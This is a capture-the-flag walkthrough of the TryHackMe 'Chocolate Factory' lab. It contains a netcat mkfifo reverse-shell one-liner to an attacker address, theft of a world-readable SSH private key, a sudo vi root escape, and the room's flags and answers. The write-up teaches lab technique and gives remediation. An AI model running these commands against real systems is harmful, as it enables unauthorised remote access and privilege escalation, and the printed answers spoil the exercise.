# 🍫 Chocolate Factory — TryHackMe Walkthrough

> Web enumeration → leaked Fernet key inside a compiled binary → unauthenticated RCE via a web command executor → stolen SSH private key → GTFOBins vi sudo escape to root → Fernet-decrypted root flag.

![Platform](https://img.shields.io/badge/platform-TryHackMe-red)
![Difficulty](https://img.shields.io/badge/difficulty-Easy-brightgreen)
![Category](https://img.shields.io/badge/category-Web%20%7C%20GTFOBins%20%7C%20Crypto-blue)
![Tools](https://img.shields.io/badge/tools-Nmap%20%7C%20Gobuster%20%7C%20revshells.com%20%7C%20Netcat-orange)

---

## 📑 Table of Contents

- [Overview](#-overview)
- [Lab Information](https://github.com/RootedByVivek/chocolate-factory-thm-writeup/tree/main#%EF%B8%8F-lab-information)
- [Tools Used](https://github.com/RootedByVivek/chocolate-factory-thm-writeup/tree/main#%EF%B8%8F-tools-used)
- [Methodology](#-methodology)
  - [1. Reconnaissance — Nmap](#1-reconnaissance--nmap)
  - [2. Directory Brute-Forcing](#2-directory-brute-forcing)
  - [3. Finding a Live Command Executor](#3-finding-a-live-command-executor)
  - [4. Generating and Firing a Reverse Shell](#4-generating-and-firing-a-reverse-shell)
  - [5. Finding the Key Inside a Binary](#5-finding-the-key-inside-a-binary)
  - [6. Finding Charlie's Password](#6-finding-charlies-password)
  - [7. Stealing Charlie's SSH Key](#7-stealing-charlies-ssh-key)
  - [8. SSH as Charlie](#8-ssh-as-charlie)
  - [9. User Flag](#9-user-flag)
  - [10. Privilege Escalation Check](#10-privilege-escalation-check)
  - [11. Root via sudo vi](#11-root-via-sudo-vi)
  - [12. Decrypting the Root Flag](#12-decrypting-the-root-flag)
- [Room Questions & Answers](#-room-questions--answers)
- [Attack Chain](#-attack-chain)
- [Findings Summary](#-findings-summary)
- [Remediation](https://github.com/RootedByVivek/chocolate-factory-thm-writeup/tree/main#%EF%B8%8F-remediation)
- [Disclaimer](https://github.com/RootedByVivek/chocolate-factory-thm-writeup/tree/main#%EF%B8%8F-disclaimer)

---

## 🧭 Overview

**Chocolate Factory** is a Charlie and the Chocolate Factory themed TryHackMe room with a genuinely fun chain: a key hidden inside a compiled binary, a vulnerable command-execution page styled after the movie's nut-sorting room, a classic `sudo` escape to root, and a final flag that has to be decrypted with Fernet rather than simply read.

| | |
|---|---|
| **Room** | [Chocolate Factory — TryHackMe](https://tryhackme.com/room/chocolatefactory) |
| **Target** | `10.48.153.175` (internal lab range) |
| **Attacker host** | Kali Linux |
| **Objective** | Find a hidden key, recover Charlie's password, capture `user.txt`, escalate to root, decrypt and capture the root flag |

---

## 🖥️ Lab Information

| Port | Service | Version |
|------|---------|---------|
| 21 | FTP | vsftpd 3.0.5 (anonymous login allowed) |
| 22 | SSH | OpenSSH 8.2p1 (Ubuntu) |
| 80 | HTTP | Apache httpd 2.4.41 (Ubuntu) |
| 100 | unidentified | `newacct?` (unrecognized by Nmap) |

---

## 🛠️ Tools Used

- `nmap` — service/version discovery
- `gobuster` — directory brute-forcing
- [revshells.com](https://www.revshells.com) — reverse shell payload generation
- `netcat` — reverse shell listener
- `strings` — binary analysis
- `sudo -l` / GTFOBins — privilege escalation analysis
- Online Fernet decoder ([asecuritysite.com](https://asecuritysite.com/tokens/ferdecode)) — decrypting the final flag

---

## 🔬 Methodology

### 1. Reconnaissance — Nmap

```bash
nmap -A 10.48.153.175 --min-rate 1000
```

![Nmap scan results](screenshots/01-nmap-scan.png)

**Result:** Several open ports, including a couple of unusual ones — FTP (anonymous login allowed, with a single file `gum_room.jpg`), SSH, HTTP, and an unidentified service on port 100.

---

### 2. Directory Brute-Forcing

```bash
gobuster dir -u http://10.48.153.175/ -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
```

![Gobuster directory scan](screenshots/02-gobuster-scan.png)

`home.php` came back with a `200`, alongside the standard `403`s and `index.html`.

---

### 3. Finding a Live Command Executor

Browsing to `home.php` landed on an in-theme page — Charlie standing in the chocolate factory's nut-sorting room, with a plain command input box and an **Execute** button sitting over the scene.

![home.php — the Execute command box](screenshots/03-home-php-execute-box.png)

This is a straightforward **command execution** vector: whatever gets typed into that box runs server-side.

---

### 4. Generating and Firing a Reverse Shell

A reverse shell payload was generated using [revshells.com](https://www.revshells.com):

![revshells.com generating an nc mkfifo payload](screenshots/04-revshells-generator.png)

```bash
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 192.168.144.86 4444 >/tmp/f
```

A listener was started locally:

```bash
nc -lvnp 4444
```

Pasting the payload into the Execute box on `home.php` triggered the callback immediately:

![Reverse shell connection received, TTY upgraded](screenshots/05-reverse-shell-received.png)

```
connect to [192.168.144.86] from (UNKNOWN) [10.48.153.175] 54776
```

The shell was stabilized with the standard trick:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
```

![Shell stabilized, listing the web root](screenshots/06-stabilized-shell-webroot.png)

✅ Shell access as `www-data`, landing straight in `/var/www/html`.

---

### 5. Finding the Key Inside a Binary

Among the files in the web root was an oddly named binary: `key_rev_key`.

```bash
strings key_rev_key
```

![strings output on key_rev_key](screenshots/07-strings-key-rev-key.png)

Scrolling further through the output revealed the room's hidden key directly:

![The key found inside the binary](screenshots/08-key-found-in-binary.png)

```
congratulations you have found the key:
b'-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY='
```

---

### 6. Finding Charlie's Password

Also sitting in the web root was `validate.php`:

```bash
cat validate.php
```

![validate.php revealing hardcoded credentials](screenshots/16-validate-php-source.png)

```php
if($uname=="charlie" && $password=="cn7824"){
```

---

### 7. Stealing Charlie's SSH Key

With a username confirmed, the next stop was `/home/charlie`:

```bash
ls -la /home/charlie
```

![Listing charlie's home directory as www-data](screenshots/09-charlie-home-listing.png)

`teleport` and `teleport.pub` were both world-readable (`-rw-r--r--`), while `user.txt` was locked to the `charley` group only. The private key was fair game:

```bash
cat teleport
```

![Dumping the RSA private key](screenshots/10-cat-teleport-key.png)

The key was copied out, saved locally as `id`, and locked down:

![Full private key contents](screenshots/11-teleport-key-full.png)

```bash
chmod 600 id
```

![chmod 600 on the stolen key](screenshots/12-chmod-600-id.png)

---

### 8. SSH as Charlie

```bash
ssh charlie@10.48.153.175 -i id
```

![SSH login as charlie using the stolen key](screenshots/13-ssh-login-charlie.png)

✅ Direct shell access as `charlie`, no passphrase required.

---

### 9. User Flag

```bash
cd /home/charlie
ls
```

![Listing files as charlie](screenshots/14-charlie-home-files.png)

```bash
cat user.txt
```

![user.txt flag](screenshots/15-user-flag.png)

```
flag{cd5509042371b34e4826e4838b522d2e}
```

---

### 10. Privilege Escalation Check

```bash
sudo -l
```

![sudo -l showing vi is allowed as root](screenshots/17-sudo-l-vi.png)

```
User charlie may run the following commands on ip-10-48-153-175:
    (ALL : !root) NOPASSWD: /usr/bin/vi
```

A quick check on GTFOBins confirmed the shell-escape payload for `vi`:

![GTFOBins vi entry](screenshots/18-gtfobins-vi.png)

---

### 11. Root via sudo vi

```bash
sudo vi -c ':!/bin/bash' /dev/null
```

![Root shell obtained via vi shell escape](screenshots/19-sudo-vi-root-shell.png)

```
root@ip-10-48-153-175:/home/charlie#
```

✅ Root shell obtained.

```bash
cd /root
ls
```

![Listing /root — root.py found instead of root.txt](screenshots/20-root-dir-listing.png)

Instead of a plain `root.txt`, the flag this time is delivered through a Python script, `root.py`, which encrypts its message with **Fernet** symmetric encryption — the same scheme whose key was extracted from `key_rev_key` back in Step 5.

---

### 12. Decrypting the Root Flag

```bash
cat root.py
```

![root.py source — a Fernet-encrypted message decryptor](screenshots/21-root-py-source.png)

```python
from cryptography.fernet import Fernet
import pyfiglet
key=input("Enter the key:  ")
f=Fernet(key)
encrypted_mess= 'gAAAAABfdb52eejIlEaE9ttPY8ckMMfHTIw5lamAWMy8yEdGPhnm9_H_yQikhR-bPy09-NVQn8lF_PDXyTo-T7CpmrFfoVRWzlm0OffAsUM7KIO_xbIQkQojwf_unpPAAKyJQDHNvQaJ'
dcrypt_mess=f.decrypt(encrypted_mess)
mess=dcrypt_mess.decode()
```

Feeding both the encrypted token and the key found in Step 5 into an online Fernet decoder:

![Fernet decoder revealing the root flag](screenshots/22-fernet-decode-root-flag.png)

```
Decoded: flag{cec59161d338fef787fcb4e296b42124}
```

✅ The chain comes full circle — the very first artifact found unlocks the very last one.

---

## ❓ Room Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | Enter the key you found! | `-VkgXhFf6sAEcAwrC6YR-SZbiuSb8ABXeQuvhcGSQzY=` |
| 2 | What is Charlie's password? | `cn7824` |
| 3 | Enter the user flag | `flag{cd5509042371b34e4826e4838b522d2e}` |
| 4 | Enter the root flag | `flag{cec59161d338fef787fcb4e296b42124}` |

---

## 🔗 Attack Chain

```mermaid
flowchart TD
    A["Nmap scan"] -->|FTP 21 anon, SSH 22, HTTP 80, unidentified 100| B["Gobuster directory brute-force"]
    B -->|home.php found| C["Vulnerable command executor on home.php"]
    C -->|revshells.com payload| D["Shell as www-data"]
    D -->|strings key_rev_key| E["Fernet key leaked"]
    D -->|validate.php| F["Charlie's password: cn7824"]
    D -->|world-readable teleport| G["SSH private key stolen"]
    G -->|SSH as charlie| H["user.txt captured"]
    H -->|sudo -l| I["vi allowed as root GTFOBins"]
    I -->|sudo vi shell escape| J["Root shell"]
    J --> K["root.py: Fernet-encrypted message"]
    E -->|decrypt with key| K
    K --> L["root flag captured"]
```

---

## 📋 Findings Summary

| # | Finding | Severity | Root Cause |
|---|---------|----------|------------|
| 1 | Anonymous FTP login enabled | Low | Misconfigured vsftpd service |
| 2 | Unauthenticated remote command execution via `home.php` | Critical | Web application accepts and executes arbitrary user input server-side with no authentication |
| 3 | Sensitive key exposed in a compiled binary (`key_rev_key`) via `strings` | Medium | Secret material embedded in a distributable artifact instead of a secure store |
| 4 | Hardcoded credentials in `validate.php` | High | Credentials committed directly into application source code |
| 5 | World-readable SSH private key (`teleport`) | Critical | Incorrect file permissions on sensitive key material |
| 6 | `sudo` grants `vi` to a low-privilege user | Critical | Overly permissive `sudoers` configuration; `vi` is a well-known GTFOBins privilege escalation vector |

---

## 🛡️ Remediation

- **Disable anonymous FTP** unless there is a specific, documented business need.
- **Never expose a raw command-execution interface on a public web application.** If server-side execution is required, strictly validate and sandbox all input.
- **Keep secrets out of distributable binaries and source code.** Use environment variables or a secrets manager instead of embedding keys or credentials directly.
- **Audit file permissions on private keys.** `chmod 600` should be the default for any SSH private key, with no group or world access.
- **Audit `sudoers` entries against GTFOBins.** Any binary listed there (`vi`, and dozens more) should never be grantable via `sudo` to a low-privilege account without extremely narrow justification.

---

## ⚠️ Disclaimer

This walkthrough documents activity performed against a **deliberately vulnerable TryHackMe lab machine** for educational purposes only. None of the techniques described here should be used against systems you do not own or do not have explicit written authorization to test.

---

## 👤 Author

**Vivek Kumar Singh**

---

*If this walkthrough helped you, consider ⭐ starring the repo.*
